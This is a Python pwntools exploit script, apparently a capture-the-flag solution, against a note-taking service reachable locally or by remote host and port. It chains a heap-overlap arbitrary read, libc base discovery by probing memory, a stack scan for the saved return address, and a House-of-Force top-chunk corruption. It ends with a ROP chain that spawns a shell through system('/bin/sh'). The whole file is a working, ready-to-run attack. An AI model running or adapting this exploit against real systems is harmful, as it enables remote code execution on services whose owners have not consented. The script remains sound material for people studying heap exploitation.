#!/usr/bin/env python3
from pwn import *
import os, sys, glob, time

context.arch = 'amd64'
context.log_level = os.getenv('LOG', 'info')

BIN = './prob'
if len(sys.argv) >= 2 and not (len(sys.argv) == 3 and sys.argv[2].isdigit()):
    BIN = sys.argv[1]
BIN = os.path.abspath(BIN)
BIN_DIR = os.path.dirname(BIN)

def first_existing(paths):
    for x in paths:
        if x and os.path.exists(x):
            return os.path.abspath(x)
    return None

def first_glob(patterns):
    for pat in patterns:
        g = sorted(glob.glob(pat))
        if g:
            return os.path.abspath(g[0])
    return None

LIBC_FILE = first_existing([
    os.getenv('LIBC', ''),
    os.path.join(BIN_DIR, 'libc.so.6'),
    os.path.join(os.getcwd(), 'libc.so.6'),
]) or first_glob([
    os.path.join(BIN_DIR, 'libc.so*'),
    os.path.join(os.getcwd(), 'libc.so*'),
    '/mnt/data/libc.so*',
])

LD_FILE = first_existing([
    os.getenv('LD', ''),
    os.path.join(BIN_DIR, 'ld-linux-x86-64.so.2'),
    os.path.join(os.getcwd(), 'ld-linux-x86-64.so.2'),
]) or first_glob([
    os.path.join(BIN_DIR, 'ld-linux-x86-64.so*'),
    os.path.join(os.getcwd(), 'ld-linux-x86-64.so*'),
    '/mnt/data/ld-linux-x86-64.so*',
])

elf = ELF(BIN, checksec=False) if os.path.exists(BIN) else None
libc = ELF(LIBC_FILE, checksec=False) if LIBC_FILE else None
if not libc:
    log.failure('Need libc.so.6 in current dir, or pass LIBC=./libc.so.6')
    sys.exit(1)


def start():
    if len(sys.argv) == 3 and sys.argv[2].isdigit():
        return remote(sys.argv[1], int(sys.argv[2]))
    if os.getenv('USE_LD') == '1':
        if not LD_FILE:
            log.failure('USE_LD=1 needs LD=./ld-linux-x86-64.so.2')
            sys.exit(1)
        return process([LD_FILE, '--library-path', os.path.dirname(LIBC_FILE), BIN])
    return process(BIN)

p = start()
p.recvuntil(b'cmd > ')


def cmd(c):
    p.sendline(str(c).encode() if isinstance(c, int) else c)


def sla(x, y):
    p.sendlineafter(x, str(y).encode() if isinstance(y, int) else y)


def switch(i):
    cmd(0)
    sla(b'Book: ', i)
    p.recvuntil(b'cmd > ')


def write_note(slot, size, data):
    assert len(data) <= size
    cmd(1)
    sla(b'slot: ', slot)
    sla(b'size: ', size)
    p.sendafter(b'data: ', data)
    p.recvuntil(b'cmd > ')


def erase(slot):
    cmd(3)
    sla(b'slot: ', slot)
    p.recvuntil(b'cmd > ')


def read_note(slot):
    cmd(2)
    sla(b'slot: ', slot)
    return p.recvuntil(b'\ncmd > ', drop=True)


def p64x(x):
    return p64(x & 0xffffffffffffffff)


def u64x(b):
    return u64(b[:8].ljust(8, b'\x00'))

# ----------------------------------------------------------------------
# Stage 1, fat but still TCP-MSS-safe overlap.
# A(0x30) | B(0x280) | C(0x30) | book1(0x310) | d0(0x30)
# Bad backward consolidate creates A + 2*B + C = 0x560 chunk.
# User payload = 0x550 bytes (< common 1460-ish MSS), controlling 0x270 bytes
# inside book1 => 39 Note entries per refill.
# ----------------------------------------------------------------------
A1_USZ = 0x20
B1_USZ = 0x270
C1_USZ = 0x20
OVL1_USZ = 0x550
BOOK1_HDR = 0x2d0
BOOK1_OFF = 0x2e0
CTRL_BYTES = OVL1_USZ - BOOK1_OFF
CTRL_SLOTS = CTRL_BYTES // 0x10      # 39
D0_OFF = 0x910
CUR_TOP_AFTER_STAGE1_OFF = 0x930


def make_fat_overlap():
    switch(0)
    write_note(0, A1_USZ, b'A' * A1_USZ)
    write_note(1, B1_USZ, b'B' * B1_USZ)
    write_note(2, C1_USZ, b'C' * C1_USZ)

    switch(1)
    write_note(0, 0x20, b'D0' * 0x10)

    switch(0)
    erase(0)
    erase(1)
    erase(2)

    # Partial one-byte write preserves the old book1 note0 pointer for leak.
    write_note(0, OVL1_USZ, b'Z')
    leak = read_note(0)
    if len(leak) < BOOK1_OFF + 16:
        log.failure(f'fat overlap leak too short: {len(leak)}')
        p.interactive()
        sys.exit(1)

    d0_ptr = u64x(leak[BOOK1_OFF + 8: BOOK1_OFF + 16])
    heap_base = d0_ptr - D0_OFF
    curr_top = heap_base + CUR_TOP_AFTER_STAGE1_OFF
    log.success(f'book1 note0 data = {hex(d0_ptr)}')
    log.success(f'Cage heap base   = {hex(heap_base)}')
    log.success(f'Cage current top = {hex(curr_top)}')
    log.info(f'controlled book1 slots per refill = {CTRL_SLOTS}')
    return heap_base, curr_top


heap_base, curr_top = make_fat_overlap()


def refill_stage1(book1_payload=b''):
    assert len(book1_payload) <= CTRL_BYTES
    buf = bytearray(b'P' * OVL1_USZ)
    # Rebuild the real victim book1 chunk header.
    buf[BOOK1_HDR:BOOK1_HDR+8] = p64x(0x30)
    buf[BOOK1_HDR+8:BOOK1_HDR+16] = p64x(0x311)
    buf[BOOK1_OFF:BOOK1_OFF+len(book1_payload)] = book1_payload
    switch(0)
    erase(0)
    write_note(0, OVL1_USZ, bytes(buf))


def set_book1_slots(entries):
    assert len(entries) <= CTRL_SLOTS
    payload = b''.join(p64x(size) + p64x(addr) for addr, size in entries)
    refill_stage1(payload)


def read_slots_fast(n):
    """Read book1 slots 0..n-1. We pipeline the read commands to avoid one RTT per slot."""
    assert n <= CTRL_SLOTS
    req = b''.join(b'2\n' + str(i).encode() + b'\n' for i in range(n))
    p.send(req)
    outs = []
    for _ in range(n):
        p.recvuntil(b'slot: ')
        outs.append(p.recvuntil(b'\ncmd > ', drop=True))
    return outs


def batch_read(addrs, size):
    assert len(addrs) <= CTRL_SLOTS
    set_book1_slots([(a, size) for a in addrs])
    switch(1)
    return read_slots_fast(len(addrs))


def arb_read(addr, size):
    return batch_read([addr], size)[0]

# sanity: read book0 first note from Cage heap.
demo = arb_read(heap_base + 0x10, 0x20)
log.success('arb_read sanity: ' + demo[:16].hex())

# ----------------------------------------------------------------------
# Remote libc leak by safe memory probing.
# read_note() uses write(1, ptr, len).  Bad ptr => write returns EFAULT,
# process stays alive, so we can probe for mapped pages.
# ----------------------------------------------------------------------

def parse_int_env(name, default):
    s = os.getenv(name)
    if not s:
        return default
    return int(s, 0)

SCAN_START = parse_int_env('SCAN_START', 0x7e0000000000)
SCAN_END   = parse_int_env('SCAN_END',   0x7f0000000000)
SCAN_STEP  = parse_int_env('SCAN_STEP',  0x400000)       # 4 MiB
REFINE_RADIUS = parse_int_env('REFINE_RADIUS', 0x1000000) # 16 MiB


def find_any_mapped(start, end, step):
    log.info(f'coarse scan mapped pages: [{hex(start)}, {hex(end)}) step={hex(step)}')
    total = max(0, (end - start + step - 1) // step)
    done = 0
    t0 = time.time()
    cur = start
    while cur < end:
        addrs = []
        for i in range(CTRL_SLOTS):
            a = cur + i * step
            if a >= end:
                break
            addrs.append(a)
        outs = batch_read(addrs, 8)
        for a, out in zip(addrs, outs):
            if len(out) > 0:
                log.success(f'mapped probe hit at {hex(a)}: {out[:8].hex()}')
                return a
        done += len(addrs)
        if done % (CTRL_SLOTS * 64) == 0:
            rate = done / max(0.001, time.time() - t0)
            log.info(f'scan progress {done}/{total} probes ({100.0*done/max(1,total):.2f}%), {rate:.1f} probes/s')
        cur += step * CTRL_SLOTS
    return None


def find_elf_headers_around(hit, radius):
    lo = (hit - radius) & ~0xfff
    hi = (hit + radius + 0xfff) & ~0xfff
    log.info(f'refine ELF headers around [{hex(lo)}, {hex(hi)})')
    cands = []
    cur = lo
    while cur < hi:
        addrs = []
        for i in range(CTRL_SLOTS):
            a = cur + i * 0x1000
            if a >= hi:
                break
            addrs.append(a)
        outs = batch_read(addrs, 4)
        for a, out in zip(addrs, outs):
            if out.startswith(b'\x7fELF'):
                log.success(f'ELF header candidate: {hex(a)}')
                cands.append(a)
        cur += 0x1000 * CTRL_SLOTS
    return cands


def find_libc_base():
    # manual override, useful for local tests
    if os.getenv('LIBC_BASE'):
        return int(os.getenv('LIBC_BASE'), 16)

    hit = find_any_mapped(SCAN_START, SCAN_END, SCAN_STEP)
    if hit is None:
        log.failure('No mapped probe hit in default scan range.')
        log.info('Try wider/slower, e.g. SCAN_START=0x7d0000000000 SCAN_END=0x800000000000 SCAN_STEP=0x200000')
        p.interactive()
        sys.exit(1)

    cands = find_elf_headers_around(hit, REFINE_RADIUS)
    libc_sig = open(LIBC_FILE, 'rb').read(0x100)
    for cand in cands:
        data = arb_read(cand, 0x100)
        # Same Docker libc: ELF header / program-header area should match exactly.
        if data == libc_sig:
            log.success(f'libc ELF header matched: {hex(cand)}')
            return cand
        else:
            log.info(f'ELF {hex(cand)} is not provided libc')

    # Fallback: sometimes the coarse hit lands far from libc but near another lib.
    # Extend a bit more around all ELF candidates and compare again page-wise.
    log.failure('Found ELF headers, but none matched libc.so.6')
    log.info('Try increasing REFINE_RADIUS=0x3000000 or use SCAN_STEP=0x200000')
    p.interactive()
    sys.exit(1)


libc_base = find_libc_base()
libc.address = libc_base
log.success(f'libc @ {hex(libc.address)}')

rop = ROP(libc)
ret = rop.find_gadget(['ret'])[0]
pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
binsh = next(libc.search(b'/bin/sh\x00'))
system = libc.sym['system']
log.info(f'pop rdi={hex(pop_rdi)} ret={hex(ret)} system={hex(system)} binsh={hex(binsh)}')

# Leak environ / stack.
environ_sym = libc.sym.get('environ', None) or libc.sym.get('__environ')
if not environ_sym:
    log.failure('No environ symbol in libc file')
    sys.exit(1)
envp = u64x(arb_read(environ_sym, 8))
log.success(f'environ value / stack near = {hex(envp)}')

# Ubuntu 24.04 libc 2.39 candidates observed locally around __libc_start_main.
main_ret_values = set()
if '__libc_start_main' in libc.sym:
    for off in (0x80, 0x85, 0x8a, 0xf3, 0x13a):
        main_ret_values.add(libc.sym['__libc_start_main'] + off)
# Extra offsets observed from local run with the supplied libc/ld.
for off in (0x2a1ca, 0x2a280, 0x2a285, 0x2a28a, 0x2a2f3, 0x2a33a):
    main_ret_values.add(libc.address + off)
log.info('main-ret candidates: ' + ', '.join(hex(x) for x in sorted(main_ret_values)))


def scan_stack_for_saved_rip(envp):
    for span in (0x20000, 0x80000, 0x200000, 0x800000):
        lo = (envp - span) & ~0xfff
        hi = (envp + 0x2000 + 0xfff) & ~0xfff
        log.info(f'scanning stack [{hex(lo)}, {hex(hi)})')
        cur = lo
        while cur < hi:
            addrs = []
            for i in range(min(CTRL_SLOTS, (hi - cur) // 0x1000)):
                addrs.append(cur + i * 0x1000)
            if not addrs:
                break
            outs = batch_read(addrs, 0x1000)
            for page, data in zip(addrs, outs):
                for off in range(0, max(0, len(data) - 7), 8):
                    val = u64x(data[off:off+8])
                    if val in main_ret_values:
                        return page + off
            cur += 0x1000 * len(addrs)
    return None

saved_rip = scan_stack_for_saved_rip(envp)
if not saved_rip:
    log.failure('Could not find main saved RIP on stack')
    p.interactive()
    sys.exit(1)
log.success(f'main saved RIP slot = {hex(saved_rip)}')

# ----------------------------------------------------------------------
# Stage 2: tiny top chunk corruption, same as robust local full chain.
# ----------------------------------------------------------------------
A2_USZ = 0x20
B2_USZ = 0x40
C2_USZ = 0x20
D2_USZ = 0x20
OVL2_USZ = 0xf0
TOP2_HDR_OFF = 0xd0
CUR_TOP_AFTER_STAGE2_OFF = CUR_TOP_AFTER_STAGE1_OFF + 0x30 + 0x50 + 0x30 + 0x30


def corrupt_top_size():
    switch(0)
    write_note(3, A2_USZ, b'a' * A2_USZ)
    write_note(4, B2_USZ, b'b' * B2_USZ)
    write_note(5, C2_USZ, b'c' * C2_USZ)
    write_note(6, D2_USZ, b'd' * D2_USZ)

    erase(3)
    erase(4)
    erase(5)

    buf = bytearray(b'T' * OVL2_USZ)
    d_hdr = TOP2_HDR_OFF - 0x30
    buf[d_hdr:d_hdr+8] = p64x(0x30)
    buf[d_hdr+8:d_hdr+16] = p64x(0x31)
    buf[TOP2_HDR_OFF:TOP2_HDR_OFF+8] = p64x(0x30)
    buf[TOP2_HDR_OFF+8:TOP2_HDR_OFF+16] = p64x(0xffffffffffffffff)
    write_note(3, OVL2_USZ, bytes(buf))
    new_top = heap_base + CUR_TOP_AFTER_STAGE2_OFF
    log.success(f'top size corrupted; real top header = {hex(new_top)}')
    return new_top

new_top = corrupt_top_size()

target_payload = saved_rip - 8
target_header = target_payload - 0x10
delta = (target_header - new_top) & 0xffffffffffffffff
filler_user_size = delta - 0x10
log.success(f'House-of-Force target payload = {hex(target_payload)}')
log.info(f'filler user size = {hex(filler_user_size)}')

switch(0)
write_note(7, filler_user_size, b'F')

payload = flat(
    0xdeadbeefdeadbeef,
    ret,
    pop_rdi,
    binsh,
    system,
)
write_note(8, len(payload), payload)
log.success('ROP written. Exiting main to trigger system("/bin/sh")')
cmd(6)
p.interactive()
